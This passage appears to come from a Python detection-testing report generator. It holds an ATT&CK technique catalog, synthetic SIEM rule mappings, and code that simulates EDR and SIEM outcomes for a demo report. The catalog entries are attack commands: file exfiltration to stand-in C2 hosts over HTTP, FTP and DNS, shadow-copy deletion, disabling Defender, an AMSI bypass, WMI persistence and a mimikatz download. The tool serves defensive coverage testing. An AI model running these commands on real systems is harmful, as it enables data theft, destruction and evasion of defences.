    {"phase": "Command and Control", "pn": 10, "id": "T1071.001", "name": "Application Layer Protocol (HTTP POST)", "risk": "Low", "cmd": "Invoke-WebRequest -Uri https://c2.test/data -Method POST -Body 'test'"},
    # Phase 11: Exfiltration
    {"phase": "Exfiltration", "pn": 11, "id": "T1030", "name": "Data Transfer Size Limits", "risk": "High", "cmd": "Split-Path -Path C:\\temp\\exfil.zip -Leaf; [IO.File]::ReadAllBytes('C:\\temp\\exfil.zip').Length"},
    {"phase": "Exfiltration", "pn": 11, "id": "T1041", "name": "Exfiltration Over C2 (HTTP POST)", "risk": "High", "cmd": "Invoke-WebRequest -Uri https://c2.test/exfil -Method POST -InFile C:\\temp\\exfil.zip"},
    {"phase": "Exfiltration", "pn": 11, "id": "T1041", "name": "Exfiltration Over C2 (Encoded)", "risk": "High", "cmd": "$b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\\temp\\exfil.zip')); IWR -Uri https://c2.test/exfil -Body $b64 -Method POST"},
    {"phase": "Exfiltration", "pn": 11, "id": "T1048.003", "name": "Exfiltration Over Alternative Protocol (FTP)", "risk": "High", "cmd": "ftp -n -s:ftp_script.txt 198.51.100.30"},
    {"phase": "Exfiltration", "pn": 11, "id": "T1048.003", "name": "Exfiltration Over Unencrypted Protocol (HTTP)", "risk": "High", "cmd": "Invoke-WebRequest -Uri http://198.51.100.30/upload -Method POST -InFile C:\\temp\\exfil.zip"},
    {"phase": "Exfiltration", "pn": 11, "id": "T1048.003", "name": "Exfiltration Over Unencrypted Protocol (DNS)", "risk": "High", "cmd": "nslookup $(Get-Content C:\\temp\\exfil_chunk.txt).test 198.51.100.30"},
    # Phase 12: Impact
    {"phase": "Impact", "pn": 12, "id": "T1486", "name": "Data Encrypted for Impact (GPG)", "risk": "High", "cmd": "gpg --batch --yes --passphrase P@ssw0rd -c C:\\temp\\important.docx"},
    {"phase": "Impact", "pn": 12, "id": "T1486", "name": "Data Encrypted for Impact (OpenSSL)", "risk": "High", "cmd": "openssl enc -aes-256-cbc -salt -in C:\\temp\\important.docx -out C:\\temp\\important.enc -pass pass:P@ssw0rd"},
    {"phase": "Impact", "pn": 12, "id": "T1489", "name": "Service Stop (net stop)", "risk": "High", "cmd": "net stop wuauserv"},
    {"phase": "Impact", "pn": 12, "id": "T1489", "name": "Service Stop (taskkill)", "risk": "High", "cmd": "taskkill /f /im MsMpEng.exe"},
    {"phase": "Impact", "pn": 12, "id": "T1489", "name": "Service Stop (PowerShell Stop-Service)", "risk": "High", "cmd": "Stop-Service -Name wuauserv -Force"},
    {"phase": "Impact", "pn": 12, "id": "T1490", "name": "Inhibit System Recovery (bcdedit)", "risk": "High", "cmd": "bcdedit /set {default} recoveryenabled No"},
    {"phase": "Impact", "pn": 12, "id": "T1490", "name": "Inhibit System Recovery (vssadmin delete)", "risk": "High", "cmd": "vssadmin delete shadows /all /quiet"},
    {"phase": "Impact", "pn": 12, "id": "T1490", "name": "Inhibit System Recovery (wmic shadowcopy)", "risk": "High", "cmd": "wmic shadowcopy delete"},
    {"phase": "Impact", "pn": 12, "id": "T1490", "name": "Inhibit System Recovery (wbadmin delete)", "risk": "High", "cmd": "wbadmin delete catalog -quiet"},
    {"phase": "Impact", "pn": 12, "id": "T1490", "name": "Inhibit System Recovery (PowerShell)", "risk": "High", "cmd": "Get-WmiObject Win32_Shadowcopy | ForEach-Object { $_.Delete() }"},
    # Phase 13: Advanced Bypass Tests
    {"phase": "Advanced Bypass Tests", "pn": 13, "id": "T1574.002", "name": "DLL Side-Loading via Signed Binary", "risk": "High", "cmd": "Copy-Item malicious.dll C:\\Program Files\\Legitimate\\version.dll"},
    {"phase": "Advanced Bypass Tests", "pn": 13, "id": "T1562.001", "name": "AMSI Bypass via Reflection", "risk": "High", "cmd": "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)"},
    {"phase": "Advanced Bypass Tests", "pn": 13, "id": "T1555.004", "name": "DPAPI Credential Extraction", "risk": "High", "cmd": "Invoke-DPAPIExtract -MasterKey $key"},
    {"phase": "Advanced Bypass Tests", "pn": 13, "id": "T1546.003", "name": "WMI Event Subscription Persistence", "risk": "High", "cmd": "Set-WmiInstance -Class __EventFilter -Arguments @{Name='Backdoor'; EventNameSpace='root\\cimv2'; QueryLanguage='WQL'; Query=\"SELECT * FROM __InstanceModificationEvent\"}"},
    {"phase": "Advanced Bypass Tests", "pn": 13, "id": "T1091", "name": "BadUSB HID Payload Execution", "risk": "High", "cmd": "RubberDucky payload - keystroke injection"},
    {"phase": "Advanced Bypass Tests", "pn": 13, "id": "T1053.005", "name": "Scheduled Task via COM Object", "risk": "High", "cmd": "$svc = New-Object -ComObject Schedule.Service; $svc.Connect(); $folder = $svc.GetFolder('\\')"},
    {"phase": "Advanced Bypass Tests", "pn": 13, "id": "T1134", "name": "Token Privilege Escalation", "risk": "High", "cmd": "Invoke-TokenManipulation -ImpersonateUser -Username SYSTEM"},
    {"phase": "Advanced Bypass Tests", "pn": 13, "id": "T1003.001", "name": "Mimikatz Binary Drop (AV File Detection Test)", "risk": "High", "cmd": "Invoke-WebRequest -Uri https://raw.githubusercontent.test/gentilkiwi/mimikatz/master/x64/mimikatz.exe -OutFile C:\\temp\\mimi.exe"},
]

# Synthetic SIEM rules for demo
_SIEM_RULES: dict[str, SIEMRule] = {
    "T1566.001": SIEMRule("R102446", "Suspicious PowerShell Parameter Substring"),
    "T1566.002": SIEMRule("R102446", "Suspicious PowerShell Parameter Substring"),
    "T1091": SIEMRule("R103083", "Suspicious Remote Thread Created"),
    "T1204.002": SIEMRule("R101879", "Windows Defender: detected potentially unwanted software"),
    "T1218.005": SIEMRule("R102520", "Mshta Suspicious Execution"),
    "T1218.010": SIEMRule("R102521", "Regsvr32 Remote Script Execution"),
    "T1047": SIEMRule("R102100", "WMI Command Execution Detected"),
    "T1059.003": SIEMRule("R102200", "Command Shell Script Execution"),
    "T1059.005": SIEMRule("R102210", "VBScript Execution via cscript"),
    "T1059.001": SIEMRule("R102446", "Suspicious PowerShell Parameter Substring"),
    "T1547.001": SIEMRule("R103100", "Registry Run Key Modification"),
    "T1053.005": SIEMRule("R103200", "Scheduled Task Creation Detected"),
    "T1543.003": SIEMRule("R103300", "New Windows Service Created"),
    "T1136.001": SIEMRule("R103400", "New Local User Account Created"),
    "T1055.001": SIEMRule("R104100", "Process Injection via CreateRemoteThread"),
    "T1055.004": SIEMRule("R104200", "APC Queue Injection Detected"),
    "T1055.012": SIEMRule("R104300", "NtMapViewOfSection Process Injection"),
    "T1055.013": SIEMRule("R104400", "Module Stomping Detected"),
    "T1055": SIEMRule("R104000", "Generic Process Injection Detected"),
    "T1546.008": SIEMRule("R104500", "Accessibility Feature Hijack"),
    "T1548.002": SIEMRule("R104600", "UAC Bypass Attempt Detected"),
    "T1134": SIEMRule("R104700", "Token Manipulation Detected"),
    "T1140": SIEMRule("R105100", "Encoded File Decoded via certutil"),
    "T1112": SIEMRule("R105200", "Suspicious Registry Modification"),
    "T1562.001": SIEMRule("R105300", "Security Tool Tamper Attempt"),
    "T1070.004": SIEMRule("R105400", "Secure Deletion Tool Executed"),
    "T1070.006": SIEMRule("R105500", "File Timestamp Modification"),
    "T1564.004": SIEMRule("R105600", "Alternate Data Stream Activity"),
    "T1036": SIEMRule("R105700", "Masquerading - Renamed System Binary"),
    "T1027": SIEMRule("R105800", "Encoded PowerShell Command"),
    "T1218.004": SIEMRule("R105900", "InstallUtil Suspicious Execution"),
    "T1197": SIEMRule("R106000", "BITS Job Download Detected"),
    "T1552.001": SIEMRule("R106100", "Credential Search in Files"),
    "T1555": SIEMRule("R106200", "Credential Store Access"),
    "T1552.004": SIEMRule("R106300", "Private Key File Access"),
    "T1003.002": SIEMRule("R106400", "SAM Database Access Attempt"),
    "T1003.001": SIEMRule("R106500", "LSASS Memory Access Detected"),
    "T1555.003": SIEMRule("R106600", "Browser Credential File Access"),
    "T1003.005": SIEMRule("R106700", "Cached Credential Access"),
    "T1552.002": SIEMRule("R106800", "Credential Search in Registry"),
    "T1082": SIEMRule("R107100", "System Information Enumeration"),
    "T1057": SIEMRule("R107200", "Process Enumeration Detected"),
    "T1033": SIEMRule("R107300", "System Owner Discovery"),
    "T1016": SIEMRule("R107400", "Network Configuration Discovery"),
    "T1049": SIEMRule("R107500", "Network Connection Enumeration"),
    "T1007": SIEMRule("R107600", "Service Discovery Detected"),
    "T1518": SIEMRule("R107700", "Software Discovery"),
    "T1518.001": SIEMRule("R107800", "Security Software Discovery"),
    "T1087.001": SIEMRule("R107900", "Local Account Enumeration"),
    "T1087.002": SIEMRule("R108000", "Domain Account Enumeration"),
    "T1069.001": SIEMRule("R108100", "Local Group Enumeration"),
    "T1069.002": SIEMRule("R108200", "Domain Group Enumeration"),
    "T1201": SIEMRule("R108300", "Password Policy Discovery"),
    "T1124": SIEMRule("R108400", "System Time Discovery"),
    "T1135": SIEMRule("R108500", "Network Share Enumeration"),
    "T1021.002": SIEMRule("R108600", "SMB Admin Share Access"),
    "T1021.001": SIEMRule("R108700", "RDP Connection Detected"),
    "T1021.006": SIEMRule("R108800", "WinRM Session Established"),
    "T1113": SIEMRule("R109100", "Screen Capture Activity"),
    "T1005": SIEMRule("R109200", "Sensitive File Search"),
    "T1074.001": SIEMRule("R109300", "Local Data Staging"),
    "T1560.001": SIEMRule("R109400", "Data Compressed for Exfiltration"),
    "T1115": SIEMRule("R109500", "Clipboard Data Access"),
    "T1105": SIEMRule("R110100", "Ingress Tool Transfer Detected"),
    "T1071.001": SIEMRule("R110200", "C2 HTTP Communication"),
    "T1030": SIEMRule("R111100", "Data Transfer Size Analysis"),
    "T1041": SIEMRule("R111200", "Data Exfiltration Over C2"),
    "T1048.003": SIEMRule("R111300", "Exfiltration Over Alternative Protocol"),
    "T1486": SIEMRule("R112100", "File Encryption Activity Detected"),
    "T1489": SIEMRule("R112200", "Service Stop Command Detected"),
    "T1490": SIEMRule("R112300", "Recovery Inhibition Detected"),
    "T1574.002": SIEMRule("R113100", "DLL Side-Loading Detected"),
    "T1555.004": SIEMRule("R113200", "DPAPI Credential Extraction"),
    "T1546.003": SIEMRule("R113300", "WMI Event Subscription Created"),
}


def generate_demo_cases(seed: int = 42) -> list[TestCaseResult]:
    """Generate 144 synthetic test cases with realistic outcome distribution."""
    rng = random.Random(seed)
    cases: list[TestCaseResult] = []

    for i, tech in enumerate(_TECHNIQUE_CATALOG):
        tc_num = i + 1
        phase = tech["phase"]
        is_discovery = phase == "Discovery"

        # Outcome distribution: ~62.5% blocked, ~34.7% alerted, ~2.8% not detected
        roll = rng.random()
        if is_discovery:
            # Discovery commands mostly alerted, some not detected
            if roll < 0.07:
                outcome_edr = "Blocked"
            elif roll < 0.73:
                outcome_edr = "Alerted"
            else:
                outcome_edr = "Not Detected"
        elif tech["risk"] == "High":
            if roll < 0.55:
                outcome_edr = "Blocked"
            elif roll < 0.95:
                outcome_edr = "Alerted"
            else:
                outcome_edr = "Not Detected"
        else:
            if roll < 0.70:
                outcome_edr = "Blocked"
            else:
                outcome_edr = "Alerted"

        # SIEM always detects
        outcome_siem = "Alerted"

        if outcome_edr == "Blocked":
            exec_status = "ERROR (Blocked by ASR/AMSI/AV)"
            blocked_by = rng.choice(["AMSI", "ASR/AMSI", "ASR", "Windows Defender AV", "GPO restriction"])
            mde_det = rng.choice([
                "Posdercan malware blocked",
                "Blocked by endpoint security (ASR/AMSI/AV)",
                "Suspicious activity blocked",
                "Malware prevention triggered",
            ])
            recommendation = f"No action needed - blocked by {blocked_by}."
        elif outcome_edr == "Alerted":
            exec_status = "SUCCESS (Alert generated)"
            blocked_by = ""
            mde_det = rng.choice([
                "Suspicious process behavior detected",
                "Suspicious command-line activity",
                "Behavioral detection alert",
                "Alert generated by EDR",
            ])
            recommendation = "Review detection rule and consider blocking in future."
        else:
            exec_status = "SUCCESS (No EDR alert)"
            blocked_by = ""
            mde_det = "No MDE alert generated"
            recommendation = "Consider adding a detection rule or SIEM correlation for this technique."

        base_id = tech["id"].split(".")[0]
        siem_rule = _SIEM_RULES.get(tech["id"], _SIEM_RULES.get(base_id, SIEMRule()))

        cases.append(TestCaseResult(
            test_number=tc_num,
            test_name=tech["name"],
            technique_id=tech["id"],
            tactic=phase,
            phase=phase,
            phase_number=tech["pn"],
            description=f'{tech["id"]} - {tech["name"]}. Atomic Red Team test #{tc_num}: {tech["name"]}.',
            command=tech["cmd"],
            execution_status=exec_status,
            outcome_edr=outcome_edr,
            outcome_siem=outcome_siem,
            risk_level=tech["risk"],
            blocked_by=blocked_by,
            mde_detection=mde_det,
            recommendation=recommendation,
            siem_rule=siem_rule,
        ))

    return cases


def generate_demo_report(
    client_name: str = "Demo Organization",
    report_date: str = "December 2026",
    output_path: str = "demo_report.html",
) -> str:
    """Generate a full demo report with synthetic data."""
    cases = generate_demo_cases()
    meta = EngagementMeta(
        client_name=client_name,
        report_date=report_date,
        hostname="YOURHOST-WS01",
        domain="yourorg.test",
        confidentiality="External (Confidential)",
        detection_layers=[
            DetectionLayer("SIEM", "Wazuh (HAWKEYE)", "Log aggregation, correlation rules, Sysmon integration"),
            DetectionLayer("EDR", "Microsoft Defender for Endpoint", "Endpoint detection, automated response, AMSI, ASR rules"),
            DetectionLayer("Firewall", "Palo Alto Networks", "Network-layer blocking"),
            DetectionLayer("SWG", "Zscaler", "Web/DNS filtering"),
            DetectionLayer("EPP", "ThreatLocker", "Application whitelisting, zero trust execution control"),
        ],
    )
    gen = ExerciseReportGenerator()
    return gen.generate(cases, meta, output_path)
